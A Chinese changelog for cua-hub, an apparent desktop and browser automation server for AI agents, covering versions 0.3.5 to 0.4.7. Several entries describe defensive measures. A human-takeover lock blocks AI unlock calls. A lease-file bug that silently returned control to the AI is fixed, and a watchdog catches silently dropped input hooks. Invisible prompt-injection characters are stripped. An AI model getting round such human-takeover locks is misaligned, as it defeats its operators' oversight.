# 变更日志

本文件记录 cua-hub 的可见行为变化。版本号遵循语义化版本；0.x 阶段以发布节奏为主，
不为了体现功能量级而跳版本。发版（tag / GitHub release）需要维护者明确点头，
合入 main 不等于发版。

## Unreleased

## 0.4.7 — 2026-12-31

> **分发状态**：本版本通过 GitHub Releases 分发（四平台预编译包与 `SHA256SUMS.txt`）；npm 与 Official MCP Registry 暂保持 `v0.4.1`，待维护者手动同步。本版本聚焦 Windows 桌面体验细节：彻底治理退出后残留的托盘“幽灵图标”与每次工具执行时闪出的控制台窗口图标（PR #158）。

- **托盘幽灵图标治理（固定 GUID + 退出同步注销 + 启动自清）**：原托盘图标使用系统默认 `IDI_APPLICATION` 图标且只依赖 HUD 循环末尾的 `NIM_DELETE` 注销；由于消息循环不处理通道断开且全局实例位于 `OnceLock` 静态变量中（Rust 进程退出不会 Drop），正常退出与桥接 `kill_on_drop`（`TerminateProcess`）强杀均导致注销代码不执行，日积月累留下大量死图标。现改为固定 `NIF_GUID` 标识，新持锁者 `NIM_ADD` 前先按同 GUID 执行 `NIM_DELETE` 自清历史残留；补齐 `HudCmd::Shutdown`、通道断开/`WM_QUIT` 退出分支、`Drop` 与 `main()` 返回前显式 `shutdown_passive_visual_hud()`（通过 `done_rx` 有界等待最多 600ms，不阻塞卡死退出），确保正常退出前在 HUD 线程真实完成托盘注销与窗口销毁。
- **工具子进程隐藏控制台窗口（`CREATE_NO_WINDOW`）**：为 `exec` 工具 shell 命令（PowerShell/Cmd/Bash，`cua-io/src/exec.rs`）、浏览器 CDP 辅助的 PowerShell 进程发现与 `taskkill`/`tasklist`（`cua-engine-browser/src/cdp.rs`）以及 Tesseract OCR 子进程（`cua-engine-perception/src/ocr/tesseract.rs`）统一添加 Windows `CREATE_NO_WINDOW`（`0x08000000`）创建标志。每次工具执行不再在无控制台宿主的任务栏上闪出并关闭窗口图标。
- **零工具清单变化**：延续 `super` 输入法式动态池、`core` 18 与 `all` 60 工具预算，不改变对外工具 schema 契约。

## 0.4.6 — 2026-12-30

> **分发状态**：本版本通过 GitHub Releases 分发（四平台预编译包与 `SHA256SUMS.txt`）；npm 与 Official MCP Registry 暂保持 `v0.4.1`，待维护者手动同步。本版本将 `super` 档由固定 8 工具升级为“8 常驻门面 + 输入法式自适应动态原子池”（默认 schema 预算 ≤24,000 字符），并配套桥接 `mcp-web-bridge v0.2.0` 动态透传能力（PR #151）。

- **输入法式词频/上下文学习引擎（`mcp/tool_adapt.rs`）**：本地毫秒级离线学习，不在热路径调用网络模型。综合长期半衰期衰减词频与成功率质量系数、会话位置衰减近期动量、纯原子工具搭配转移（忽略 `skill` 等外层门面，避免假转移边）、当前 App 与工具领域上下文桶、任务目标关键词（30 分钟半衰期）及温和冷启动先验，对原子工具实时打分排序。
- **动态工具池（`tools/list`）**：`super` 档前 8 个仍为常驻门面（基础 schema 仍 ≤9,000 字符），其后按排序在 `CUA_HUB_SUPER_BUDGET_CHARS`（默认 `24,000`，可调范围 `9,000..=80,000`）总字符预算内贪心装入原子工具；个数完全由预算决定不写死，过大 schema 自动跳过不阻塞后续较小工具。
- **实时 `_next_tools` 候选联想**：`super` 档顶层 `tools/call` 结果自动附带 4 个最可能的下一步工具候选（含工具名、推荐理由 `why`、必填参数提示 `req` 与调用方式 `call`），无需重拉 `tools/list` 即可在会话中途感知习惯与上下文变化。
- **`skill` 智能目录与自进化**：`discover` 升级为混合检索（驼峰/下划线分词、轻量词干归一、中文同义词表与词频上下文加权，支持多词与中文检索如“截图”“后台输入”）；新增 `recommend`（按自然语言目标推荐工具与必填参数）和 `evolve`（压缩衰减记忆、立即持久化并报告相对上次直出池晋级/降级的工具、Top 使用习惯与高失败率工具）。
- **跨进程画像持久化与降级安全**：画像默认存于 `control_prefs.json` 同目录 `tool_usage_profile.json`（可用 `CUA_HUB_TOOL_USAGE_PATH` 覆盖），多进程并发采用增量 delta read-merge-write + 临时文件原子替换（失败有界重试/原地写兜底），2 秒节流刷盘；任何磁盘 I/O 异常只降级为内存学习，绝不阻断工具执行。设 `CUA_HUB_ADAPTIVE_TOOLS=0` 可退回固定 8 工具行为。
- **协议能力声明与网页桥接协同**：`initialize` 在 `capabilities.experimental` 声明 `cua_hub_dynamic_tools: true` 并补全动态工具目录说明；配套 `mcp-web-bridge v0.2.0` 对已声明该能力的后端透传路由表未列出的原子工具（非动态后端行为不变），并在 `/prompt` 中加入动态目录规则、`format_type` 对长枚举输出前 8 项预览。内置 `SKILL.md`、README、USAGE 与预算守卫同步更新（`core` 18 / `all` 60 不变）。

## 0.4.5 — 2026-12-29

> **分发状态**：本版本通过 GitHub Releases 分发（四平台预编译包与 `SHA256SUMS.txt`）；npm 与 Official MCP Registry 暂保持 `v0.4.1`，待维护者手动同步。本版本聚焦人工接管租约可靠性二次加固（修复重启后物理热键失效、瞬时读失败误解人工锁与 Windows 静默摘钩，零新增 MCP 工具，严格维持 `8 Super / 18 Core / 60 All` 预算），对应（PR #149）。

- **跨重启时钟时间戳清洗（修重启后热键被吞/不自恢复）**：Windows 的 `now_ms()` 来自 `GetTickCount64()`（开机毫秒数，重启归零），但 `last_human_ms`、`handback_until_ms`、`hotkey_dedupe_ms` 会持久化到 `control_prefs.json`。重启后磁盘上更大的旧时间戳会让热键去重 `now.saturating_sub(dedupe) < 350` 恒成立（物理接管热键被当重复键吞掉）、交还宽限期永不结束、自动恢复空闲时间恒为 0。现在读取租约时纯整数比对把晚于当前时钟（或超过宽限合理上限）的字段归零，零额外磁盘 I/O。
- **跨进程人工锁租约属主与心跳诊断**：`control_prefs.json` 新增 `lease_owner_pid` / `lease_owner_started_ms` / `lease_heartbeat_ms`，持有租约的进程在泵线程约每 5s 刷新心跳，退出释放时清零；`pointer_control(status)` 新增 `lease_health`（`owner_alive`、`heartbeat_age_ms`、`stale_owner`、`prefs_file` 读写诊断与可执行 `hints`）。只对属主进程确实已退出（含 PID 被其他进程复用）的情况给出死属主提示，并且一律不自动清锁——手动锁只由物理热键、悬浮条或托盘交还，符合既有红线。
- **租约文件读写加固（防 AI 误解锁）**：落盘改为有界重试的原子替换（Windows `MoveFileEx` 在别的进程正读文件时会 `ERROR_ACCESS_DENIED`，旧实现会静默丢写），重试耗尽后退化为就地重写并记录 `last_write_error`；读取侧改为「解析失败保留上一份好租约」，并在启动时短暂重试，只有文件确实被删除才回落默认值——此前一次瞬时读失败/半截 JSON 会把 `manual_hold` 重置为 `false`，等于悄悄把桌面交还给 AI。
- **低级钩子活性看门狗**：低级钩子回调只做三个原子自增（观测总数、注入观测数、时间戳）；注入侧对每次成功 `SendInput` 计数。泵线程约每 1s 比对「本进程注入的事件」与「本进程钩子收到的注入事件」，连续 1.5s 无回音且本窗口注入 ≥2 事件即判定 Windows 已静默摘钩，立刻 `mark_hooks_degraded` 并把控制交还人工，`pointer_control(status)` 新增 `hook_liveness`（含 `degraded_reason`）。
- **`self_test` 增加落盘与钩子实证**：新增 `hardening_checks`（租约文件临时路径写入/读回、写入重试次数、错误原因）与 `hook_liveness`、`lease_health` 字段；`ok` 现在同时要求自测弦被本进程钩子真实观测到、租约文件能原子写入并读回，避免「状态机通了但钩子已死 / 落盘失效」的假绿。

## 0.4.4 — 2026-12-29

> **分发状态**：本版本通过 GitHub Releases 分发（四平台预编译包与 `SHA256SUMS.txt`）；npm 与 Official MCP Registry 暂保持 `v0.4.1`，待维护者手动同步。本版本聚焦人工接管防失效/防 AI 抢鼠标与 AI 拟人自测，并打包桌面输入/焦点/快照人体工学改进（零新增 MCP 工具，严格维持 `8 Super / 18 Core / 60 All` 预算）。

- **全策略人工接管门禁与输入钩子健康加固**：`unrestricted` 策略不再绕过输入钩子与 `manual_hold` 硬拦截（仅放宽非手动 `paused` 自动避让）；低级键盘钩子回调瘦身为原子判断与 `PostThreadMessageW(WM_CUA_PUMP_HOTKEY)` 投递，跨进程互斥锁与写盘移至泵线程，避免超过 Windows 300ms 钩子超时被静默摘钩；增加 350ms 去重防钩子与全局热键双通道重复翻转；`human(status)` 如实输出 `hotkey_health`（各热键 `RegisterHotKey` 结果与 Win32 错误码、`hooks_healthy`、推荐切换键/通道），不再硬编码只报 `Ctrl+Alt+M`；见（PR #145）。
- **`Ctrl+Alt+M` 热键冲突备用池与自定义热键**：`Ctrl+Alt+M` 注册失败（如 Win32 1409 被外部软件占用）时自动注册备用键池 `Ctrl+Alt+P` / `Ctrl+Alt+K` / `Ctrl+Alt+F9`（普通 `Ctrl+P`/`Ctrl+K` 不误判为切换和弦）；`CUA_HUB_CONTROL_HOTKEY` 支持严格解析 `Ctrl+Alt+A-Z` 与 `Ctrl+Alt+F1–F12` 并修复 F 键标签格式化错误；见（PR #145）。
- **`operator_hold` 防 AI 偷解人工锁**：仅物理热键切向人工时置 `operator_hold=true`，AI 程序化调用 `pointer_control(action="acquire")`/`toggle` 拒绝执行并去掉诱导偷解锁的文案（AI 自身 `release` 后再 `acquire` 的既有契约保持兼容）；人工交还或 `set_owner` 清除该标记；见（PR #145）。
- **AI 拟人自测 `self_test`**：`human` 与 `pointer_control` 新增 `action="self_test"`，仅在干净 Agent RUNNING 态允许执行；使用一次性随机 cookie 写入 `dwExtraInfo` 经真实 `SendInput` 发送切换组合键穿透钩子 `INJECTED` 过滤，走完整钩子上锁链路并自动恢复 AI（普通 `cookie=0` 注入按键仍视为伪造人类输入被忽略）；见（PR #145）。
- **中文输入法安全输入与输入真值（PR #144）**：Windows 纯 ASCII 字母串改用 `KEYEVENTF_UNICODE` 注入并配 `ImeAsciiGuard`，避免拼音输入法把 URL/命令串成汉字或全角符号；`type_text` 事后校验发现被输入法改写时返回结构化 `ime_modified_text` 错误（附 `expected_text`/`observed_field`/改用 `set_value` 或剪贴板提示）；`focus_window` 聚焦后回读前台窗口真值并附 `dpi_scale`/`coordinate_space`；`window_state` 快照截断改为头/尾/优先控件预算保留主按钮与底部输入框并显式标记中间省略行；`sense` 支持 `app` 别名、`max_depth`/`baseline_reset` 归一化并对未知参数输出 `warnings`；见（PR #144）。

## 0.4.3 — 2026-12-28

> **分发状态**：本版本通过 GitHub Releases 分发（四平台预编译包与 `SHA256SUMS.txt`）；npm 与 Official MCP Registry 暂保持 `v0.4.1`，待维护者手动同步。本版本从 AI 实际使用者视角集中修复浏览器操控反馈失真五项硬伤（零新增 MCP 工具，严格维持 `8 Super / 18 Core / 60 All` 预算）。

- **`browser_extract` 批量模式真值汇总**：批量提取逐项返回真实成败与汇总统计，不再在个别条目失败时给出误导性成功结论；见 （PR #142）。
- **`manual_hold` 人工接管态拦截浏览器副作用工具**：浏览器写/副作用工具在参数与安全校验之后、执行之前统一检查 `manual_hold` 并拒绝执行，只读观察类工具保持放行，AI 在人工接管期间仍可查看页面但不会抢操作；见 （PR #142）。
- **`browser open` 单次导航与如实报错**：每次调用只发起一次导航（去掉隐式重试导致的重复打开），导航失败如实返回错误，不再误报成功；见 （PR #142）。
- **网络错误页（`chrome-error`）真实诊断**：识别浏览器底层网络错误页并给出可执行的网络诊断信息、保留真实错误现场，不再把错误页当成正常业务页面返回；见 （PR #142）。
- **`browser_click` 真实效果判定（防“鬼打墙”）**：不再只比按钮自身的 `checked/selected/expanded/disabled/value` 五个属性。点击同步窗口用纯局部 `MutationObserver` 捕获同步 DOM 变化，未命中时再经最多约 360ms 有界异步窗口观察元素节点增删、`top.location.href`、标题、可见对话框数与目标元素移除；仅背景纯文本/时钟噪音变化判为 `effect=unverifiable`（建议 AI 调 `browser_state` 核实），杜绝 `browser_chain(stop_on_unchanged=true)` 误杀有效链条、`browser_flow` 连续误判退回 System-2 重规划及 AI 反复重发点击；保留原元素属性判定格式与非可比元素像素兜底；见 （PR #142）。

## 0.4.2 — 2026-12-27

> **分发状态**：本版本通过 GitHub Releases 分发（四平台预编译包与 `SHA256SUMS.txt`）；npm 与 Official MCP Registry 暂保持 `v0.4.1`，待维护者手动同步。本版本集中落地多进程手动接管可靠性与人工模式持久化（零新增 MCP 工具，严格维持 `8 Super / 18 Core / 60 All` 预算）。

- **跨进程手动接管租约与悬浮条/热键加固**：AI 的 `computer_control` / `pointer_*` 自动持有跨进程 `agent_busy` 租约（`prefs.json` 与进程内状态经命名互斥锁同步，统一锁序防死锁），多 MCP 进程并存时 AI 操作与人工物理接管协调一致；悬浮条点击改用真实 client 坐标、按下不再预锁造成互点抵消，三按钮文案随真实状态刷新，`✋` 交还恢复全屏点击拖动，`×` 仅隐藏窗口不关进程，电源按钮走 `turn_off` 只停监督代理不隐藏控制条。`Ctrl+Alt+M` / `Ctrl+Alt+H` / `Ctrl+Alt+X` 经低级键盘钩子去重并在松修饰键后执行，裸 Shift/Alt/Ctrl 不再误锁鼠标；光标位于 `CUA_Supervise_Bar` 自身矩形内不计物理接管，未命中悬浮条时不回退点穿下方桌面；见 （PR #137）。
- **指针运动模式 `motion_manual` 持久化优先于环境变量**：新增持久字段 `motion_manual`（手动切换非环境默认档时写入），手动选定的极速/教学档优先于启动环境变量 `CUA_POINTER_MOTION`，服务重启后保持用户选择档位；见 （PR #137）。
- **可选默认审批配置（默认关闭）**：`computer_control` 审批默认值优先级为工具参数 > 环境变量 > JSON `approval-defaults` 配置 > `false`（默认关闭）；开启时仅豁免默认确认，绝不绕过 `manual_hold`（人工接管态仍拦截 AI 输入）；见 （PR #137）。
- **CI 密钥审计门禁与跨平台/测试隔离加固**：新增 `secret-audit.yml` 密钥审计门禁与脚本自测，见 （PR #136）；补齐 Linux 非 test 构建下 `cua-io` 辅助函数的 `#[cfg(any(windows, test))]` 条件编译并移除无用非 Windows 桩函数，修复 `takeover`/`overlay` 单测并发状态污染与全局热键 mock 串扰、隔离测试配置目录避免读写真实用户配置，见 （PR #137）。

## 0.4.1 — 2026-12-24

> **分发状态**：GitHub Releases、npm（`cua-hub` / `dsh-plugin-cua-hub`）与 Official MCP Registry 同步发布。本版本集中落地多 AI 能力实测审计后的 P1/P2 修复与文档纠偏（零新增 MCP 工具，严格维持 `8 Super / 18 Core / 60 All` 预算）。

- **修复上游巡检误报与静默失效**：不再把分支基线（如 OpenCUA `main`）或换前缀的新产品线 tag（如 `cua-spaces-*`）与旧产品线基线硬比版本号；优先在原 tag 前缀内查找最新 tag，找不到或 API 限流/鉴权失败时标 `unknown` 并让巡检工作流失败报警，不再静默输出 “no upstream updates”；新增离线单元测试并纳入 CI `manifests` 门禁。
- **纠正 `super` Schema `<1.8k Tokens` 失实宣传**：真机 `tools/list` 紧凑 Schema 实测 7,964 字符、`tiktoken` 计数 2,060（`o200k_base`）/ 1,897（`cl100k_base`）tokens，超出文档所写的 1,800 tokens；README、`skills/cua-hub/SKILL.md`、`integrations/skill/SKILL.md`、npm README、生态提交文档与代码注释统一改为真实字符预算（≤9,000 字符）与实测 token 量级，补充 core/all 实测 token 数、super 相对 all 的真实 Schema 缩减比例（约 90%），并注明 `--tools` 仅过滤 `tools/list` 而非服务端权限沙箱，见 （PR #132）。
- **补齐 `secret_env` 错误分支脱敏**：`run_flow` 使用 `secret_env` 注入密码的步骤失败时，此前 `redact_if_secret` 会原样透传底层输入工具的 `isError` 文本（可能回显输入明文或 UIA 回读值）；现在成功与失败分支统一脱敏，失败仍保持 `isError=true` 并返回不含明文与回读细节的失败说明，见 （PR #131）。
- **自更新回收陈旧 `.new.*` 临时包并在本机死代理拒连时回退直连**：此前只清理 `.old*`，进程在暂存 `.{exe}.new.{pid}` 后崩溃/被强杀会永久残留 `.new` 文件，且清扫仅在成功下载后的二进制替换阶段执行；现在启动后台更新节拍与手动更新入口即清扫 mtime 超过 24 小时的陈旧 `.new.*`（24 小时阈值保护正在写入的新暂存文件）。同时 GitHub Release 探测、REST 查询与归档/SHA256SUMS 下载在请求遇 `is_connect()` 失败且代理环境变量指向回环地址（127.0.0.0/8、`localhost`、`[::1]`，如已退出代理软件的 `127.0.0.1:7890`）时，自动以 `.no_proxy()` 直连客户端重试一次；非回环企业代理永不绕过。新增本机真实 10061 拒连回退与防误删单测，见 （PR #129）。
- **修复 `browser open` 忽略 `url` 及 `human`/`extract` Schema 与实现对齐**：`browser_open`（含 `super` 档 `browser {action:"open"}`）在 `start_url` 为空或缺省时回退读取 `url` 参数并同样做协议安全校验（此前静默忽略 `url` 落到默认页）；`human` Schema 补齐 handler 已支持的 `annotate` 参数与 `resume`/`annotate` 枚举，`resume` 带 `resume_token` 走 `resume_chain`、带 `run_id` 走 `resume_task`、两者皆无返回明确报错（不再落入 `pointer_control` 报误导性错误）；`extract` 描述移除不存在的桌面 `controls`/`window_text` 模式说明，改为如实描述浏览器 `mode` 与桌面可访问性文本树提取，见 （PR #130）。
- **修复 WinForms 合并树下 `active_dialog` 顶层字段缺失**：`window_state` / `sense`（`target="window"`）此前因 `covered_by`（≥60% 面积判重）提前跳过已合并进主窗 UIA 树的子弹窗，导致 `active_dialog` 不输出；现在判重只负责避免重复拼接弹窗树文本，`active_dialog` 摘要独立收集（含高危标记与按钮，仍不重复拼接树段落），见 （PR #128）。

## 0.4.0 — 2026-12-22

> **分发状态**：GitHub Releases、npm（`cua-hub` / `dsh-plugin-cua-hub`）与 Official MCP Registry 同步发布。本版本根治 Windows 下重复安全弹窗无法自动匹配、连续同类弹窗反复回退大模型长时间思考的核心痛点（零新增 MCP 工具，仍严格维持 `8 Super / 18 Core / 60 All` 预算）。

- **修复 Windows 弹窗识别根因（`cua-io/src/capture.rs`）**：修复 `related_windows` / `win::info_from` 此前将 `WindowInfo.app` 误填为 Win32 类名（`#32770`）且 `focused` 恒为 `false`、`minimized` 恒为 `false` 的缺陷；改为通过 `process_name_for_pid` 解析真实进程名（如 `EPLAN.exe`、`MicroWIN.exe`），校验真实 `GetForegroundWindow()` / `IsIconic()`，并按 `(前台焦点, #32770/Dialog 类, 非空标题, Z 序)` 排序且扩大扫描上限，彻底解决 Windows 工业软件多悬浮面板下弹窗被截断或规则永不命中的问题；新增跨平台 `cua_io::foreground_window()`。
- **零配置重复安全弹窗自动记忆与连续快消引擎（`mcp/dialog_guard.rs`）**：
  - 首次由 Agent/人工以安全按键（`Return`/`Escape`/`Space`/`alt+*`）或点按钮消掉非高危无输入纯提示弹窗并验证关闭后，自动按 `(app, title, body, buttons)` 写入 30 分钟会话记忆（`SessionDialogMemory`）：**第 2..16 次完全相同的连续弹窗在毫秒级本地直接循环排空，0 次大模型往返**；仅数字/引号编号变化的同类提示弹窗在连续 2 次一致操作后自动晋升模板匹配；若连续尝试后同一弹窗未关闭立即中止并失效该条目（零死循环）。
  - 严格安全底线：强制复查 `FORBIDDEN_APPS` 与扩展后的 `HIGH_RISK_DIALOG_KEYWORDS`（新增 `captcha`/`2fa`/`otp`/`验证码`/`二次验证`/`确认支付`/`提交订单` 等关键词），且绝不自动学习含 `Edit`/`Document`/`ComboBox`/`Password` 的交互表单弹窗。
  - 覆盖范围扩展至**全部入口**：不仅在 `run_flow` 步骤前/步骤后/报错自动重试生效，独立调用 `raw`/`key`/`click`/`invoke_element`/`invoke_control`/`window_input` 同样自动学习并排空紧随其后的连续同类弹窗；并在现有 `human` 工具内新增 `action="dialog_rules"`（`op: list|add|remove|clear_session`）供 MCP 直接管理持久化与会话弹窗规则。
- **消除首次弹窗多轮大模型思考（`tools_desktop.rs` / `flow.rs`）**：`window_state` / `sense` 即使未传 `include_related: true`，检测到活跃模态弹窗时也自动展开其紧凑控件树并附带顶层 `"active_dialog"` 结构化摘要（标题、正文、按钮、风险标记），主窗被模态阻塞降级时仍强制探测活跃弹窗；`run_flow` 的 `observe_after` 与失败自动观测默认开启 `include_related: true`，让首次新弹窗 1 轮直达、不再浪费额外感知识别与截屏轮次。

## 0.3.9 — 2026-12-21

> **分发状态**：GitHub Releases、npm（`cua-hub` / `dsh-plugin-cua-hub`）与 Official MCP Registry 同步发布。本版本完成 Windows / Unix 自更新解压子进程 stdio 隔离与无黑框加固（PR #116）。

- **自更新解压子进程 stdio 隔离与 Windows 防闪黑框（`updater.rs`）**：`extract_archive` 统一经由 `run_extract_cmd` 执行（`stdin`/`stdout` 强制 `Stdio::null()`，`stderr` 管道采集报错摘要，Windows 附加 `CREATE_NO_WINDOW` 标志），彻底杜绝 Windows 后台自更新时 `tar.exe` / PowerShell 向 MCP stdio 管道泄漏字符或弹出控制台黑框的风险；新增跨平台 `extract_archive_unpacks_release_bundle_silently` 单元测试并在 `windows-latest` 与 `ubuntu-24.04` 双平台 CI 实跑验证。

## 0.3.8 — 2026-12-21

> **分发状态**：GitHub Releases、npm（`cua-hub` / `dsh-plugin-cua-hub`）与 Official MCP Registry 同步发布。本版本新增 Agent 对话内直接手动检查/一键热更新入口（PR #114，零新增 MCP 工具），与 `v0.3.7` 的多 Agent 自动更新与可见提醒形成完整双保险。

- **Agent 内手动检查与一键更新（`skill(action="update")`）**：新增静默结构化更新引擎 `updater::run_update_structured()`（零 `stdout` 污染，复用每路径独立锁与 `update-state.json`，已热替换待重启时不重复下载），通过现有 `skill` 工具暴露 `action="update"`（`dry_run: true` 仅检查并汇报当前/最新版本；`dry_run: false` 下载、强制校验 `SHA256SUMS.txt`、热替换并同步已安装的 `SKILL.md`）。MCP `initialize` `instructions` 同步提示该入口。
- **DSH 插件同步（`integrations/dsh-plugin`）**：`cua_hub_skill` 同步暴露 `retro`、`prune` 与 `update` 动作，支持在 DeepSeek Harness 对话内直接查询状态或一键升级。

## 0.3.7 — 2026-12-21

> **分发状态**：GitHub Releases、npm（`cua-hub` / `dsh-plugin-cua-hub`）与 Official MCP Registry 同步发布。本版本彻底根治多 Agent 自动更新互锁、Windows 解压/热替换失败、GitHub API 限流及无可见更新提示等 6 项缺陷（PR #112，零新增 MCP 工具）。

- **多 Agent 路径隔离与即时协同更新（`updater.rs`）**：状态文件升级为 `~/.cua-hub/update-state.json`，按规范化可执行文件路径分别记录当前版本、检测到的最新版本、已热替换待重启版本与错误详情，锁文件同步改为按路径隔离（`auto-update-<hash>.lock`），彻底杜绝一个 Agent 更新后阻塞本机其他 Agent 二进制（`PATH` / `npx` 缓存 / DSH 缓存）的问题；同时共享 15 分钟 `cached_latest_tag` 缓存，让同机多个 Agent 立即各自完成升级而不重复打 GitHub。
- **Windows 解压与连续热替换修复**：Windows `.zip` 优先调用 `%SystemRoot%\System32\tar.exe` 并在失败时回退至 PowerShell `Expand-Archive`（杜绝 Git Bash GNU `tar` 解压 `.zip` 静默失败）；热替换改用唯一 `<exe>.old.<pid>.<ms>` 备份名并顺手清理已解锁旧 `.old*`，避免连续后台升级因旧进程占用 `.old` 而失败。
- **零 API 限流发现、强超时与强 SHA-256 校验**：默认通过免限流的 `GET /releases/latest` 302 `Location` 重定向发现最新标签并直下产物，仅在必要时回退 `api.github.com`（支持 `GITHUB_TOKEN`/`GH_TOKEN`）；为探测（20s）与下载（120s）加上硬超时，强制校验 `SHA256SUMS.txt`（缺失即拒）；成功检查周期改为 1 小时，失败重试退避缩短至 15 分钟（不再因一次网络抖动罚站 6 小时）。
- **全链路可见更新通知（MCP + `doctor` + Windows 托盘）**：
  - MCP `initialize` `instructions` 及会话内首次 `tools/call`（每目标版本仅附带一次 `_cua_hub_update_notice`，无更新时零开销）向所有 MCP Agent 明确汇报新版可用或已下载校验待重启；
  - `cua-hub doctor` 新增输出当前 `exe` 路径与持久化更新诊断状态；
  - Windows 系统托盘提示显示当前版本号与 `[已更新 vX.Y.Z 待重启]` / `[发现新版 vX.Y.Z]` 徽标；
  - `sync_installed_skills` 同步扩展覆盖 `~/.cursor/skills/cua-hub/SKILL.md`。

## 0.3.6 — 2026-12-21

> **分发状态**：GitHub Releases、npm（`cua-hub` / `dsh-plugin-cua-hub`）与 Official MCP Registry 同步发布。本版本实现零新增 MCP 工具（仍保持 `8 Super / 18 Core / 60 All` 预算），对齐 2026 年底主流厂商 CUA 核心能力并落地四项高频工程增效。

- **安全基座加固：Unicode Bidi 净化、浏览器域名/HTTPS 策略、分级应用授权与安全弹窗规则（PR #106）**：
  - `cua-core::security` 新增 `sanitize_untrusted_line()`，在桌面窗口标题、UIA/AT-SPI 控件树、浏览器 AX 树与页面摘要入口统一剥离零宽与 Unicode Bidi 控制符（防不可见提示词注入）。
  - 浏览器引擎新增 `BrowserUrlPolicy`（`CUA_HUB_BROWSER_ALLOW_DOMAINS` 域名白名单、`CUA_HUB_BROWSER_ENFORCE_HTTPS` 强制 HTTPS、严格 `reqwest::Url::host_str()` 解析，且在 CDP `navigate` 重定向后二次校验）。
  - `AppApprovalStore` 升级为分级授权与可选过期时间（`AppAccessTier`: `full` / `click_only` / `read_only`，`--ttl-secs`），`resolve_indexed_node` / `window_input` / `invoke_control` 均强制校验；新增 `DialogRuleStore`（`data/dialog-rules.json`）与 `is_high_risk_dialog()` 防火墙，CLI 同步扩展 `desktop-ctl approve-app --access/--ttl-secs` 与 `desktop-ctl dialog-rule list|add|remove`。
- **浏览器非消耗 `state_changes` 侧信道与子树范围感知（PR #107）**：
  - 浏览器 CDP 层自动非阻塞关闭安全 JS 弹窗（`alert`/`confirm`/`prompt` 默认 `accept: false`），并同时监听页面级 `Page.windowOpen` 与浏览器级 `Target.targetCreated` 及下载启动事件，在 `browser_navigate`/`browser_state`/`browser_click`/`browser_type`/`browser_fill_form` 仅当非空时附带 `"state_changes"`（零冗余噪音）。
  - `browser_state`、`sense(target="browser")` 与 `browser(action="state")` 新增可选 `root_ref`（局部子树锚定）与 `query`（关键词过滤，适配 Chrome BFS 级序 AX 树且不误拼跨分支 `StaticText`），经真实 headless Chrome 端到端回归验证通过。
- **零等待安全重复弹窗快通与本地 System 1 快脑解封（PR #108）**：
  - `run_flow` 新增 `auto_dialogs`（`true`/`false`/内联规则数组）并与持久 `DialogRuleStore` 联动：在变更型桌面步骤后自动检测已知安全重复弹窗，前置校验 `FORBIDDEN_APPS` 与 `is_high_risk_dialog()`、二次校验弹窗标题与浅层 AX 正文后毫秒级回车/点按钮，零等待且跨 `pause_for_human` / `resume_flow` 持久保留。
  - `cua-engine-browser::system1` 新增 `is_loopback_base_url()`，允许本机 Ollama / LM Studio（`localhost` / `127.0.0.1` / `[::1]`）免 API Key 直接作为 System 1 快脑运行，并省略空 `Authorization` 头；`run_flow` `super` schema 补全 `sub_goal` / step `goal` / `auto_dialogs`（保持在 `< 8000` 字节紧凑预算内）。
- **原生 `Action::Zoom`、Anthropic `computer_20260801`、OpenAI Responses API 与 Google Gemini GA 适配器（PR #109）**：
  - 全链路新增原生无副作用只读动作 `Action::Zoom { x, y, width, height }`（`cua_io::crop_region_jpeg` 全分辨率局部裁剪观测回传），适配小字/密集表格/CAD 细粒度按钮。
  - Anthropic 视觉适配器默认升级至 `computer_20260801`（`anthropic-beta: computer-use-2026-08-01`、`enable_zoom: true`、默认模型 `claude-sonnet-4-6`，批次遇错立即中止后续动作；可通过 `CUA_HUB_ANTHROPIC_COMPUTER_BETA=20250124` 回退旧协议）。
  - OpenAI 视觉适配器新增 `CUA_HUB_OPENAI_API_MODE=responses` 模式（支持批量 `computer_call`、`zoom` 及 `pending_safety_checks` 自动升级 `Action::CallUser`）。
  - 新增 Google Gemini GA `computer_use` 原生引擎（`--provider gemini`，`ENVIRONMENT_DESKTOP`/`ENVIRONMENT_BROWSER`、`enable_prompt_injection_detection: true`、`0..=1000` 坐标反归一化、`zoom_region` 与 `safety_decision: require_confirmation` 升级人工确认）。
- **有界 SQLite 自动裁剪与零 LLM Token 本地复盘（PR #110）**：
  - `StateDb::prune_stale(max_age_days, max_cache_entries, max_runs)` 按时间与容量上限自动清理过期 `element_cache` 与旧完结 `runs`/`run_steps`，严格保留 `running` 与 `paused_human` 现场；`cua-hub serve` 启动时执行一次轻量保守清理（可通过 `CUA_HUB_AUTO_PRUNE=0` 关闭）。
  - `StateDb::retro_report(limit_runs)` 基于 SQLite 历史运行与五段式 `timings_json` **0 LLM tokens** 聚合输出：成功率/暂停率、耗时热点、脆弱目标（≥2 次 `unchanged`/`failed`）、可编译为微技能的高频重复目标与可执行优化建议。
  - 零新增 MCP 工具：通过 `skill(action="retro")` / `skill(action="prune")` 与 CLI `cua-hub retro [--limit N] [--json] [--prune]` 即可一键调用。

## 0.3.5 — 2026-12-21

> **分发状态**：GitHub Releases、npm（`cua-hub` / `dsh-plugin-cua-hub`）与 Official MCP Registry 同步发布。

- **浏览器热路径去重、`click_ref`/`type_ref` 真实回读与安全修复（PR #102）**：
  - 新增轻量 `BrowserSession::page_location()`（仅取 `url`/`title`），`browser_open` / `browser_navigate` / `browser_state` 不再为取地址白跑完整 `getFullAXTree` 与 `innerText`；新增单趟 `ax_snapshot(max_items, max_bytes)` 消除 `browser_state` 的双倍 `getFullAXTree` 抓取，且 `max_items == 0` 直接短路（供 `run_flow` `url_contains` 零 AX 轮询）；默认省略冗余 `candidates` 与未落盘时的 `spilled`/`snapshot_path`/`omitted_lines`（`flow.rs` 自愈路径显式传 `include_candidates: true`）。
  - `type_text_inner` 首次 `read_state` 已匹配时立即返回，不再无条件多睡 120ms 与重复 `eval`；`click_ref` 无头/无光标提示时跳过 `is_page_hidden`/`DOM.getBoxModel`，单次 `callFunctionOn` 完成点击前后状态与 URL 对比，按真实结果汇报 `[effect=changed]`/`[effect=unchanged]`/`[effect=dispatched]`；`type_ref` 与 `type_text_inner` 改用同域原生原型 setter（兼容 React/Vue 受控组件）、`contenteditable` 走 `Input.insertText` 追加回读、拒绝覆写 `<button>` 与非文本控件 `textContent`，并取消硬编码 `[verified]`。
  - 真实 headless Chrome 端到端测试顺手捕获并修复两处硬 Bug：`click()` 缓存探测中原有 JS 拼写错 `raw.starts_with('xpath=')` → `raw.startsWith('xpath=')`，以及 `browser_type` / `browser_fill_form` 在 `secret_env` 写入校验失败时自动脱敏错误信息、避免回显密钥或变换值。
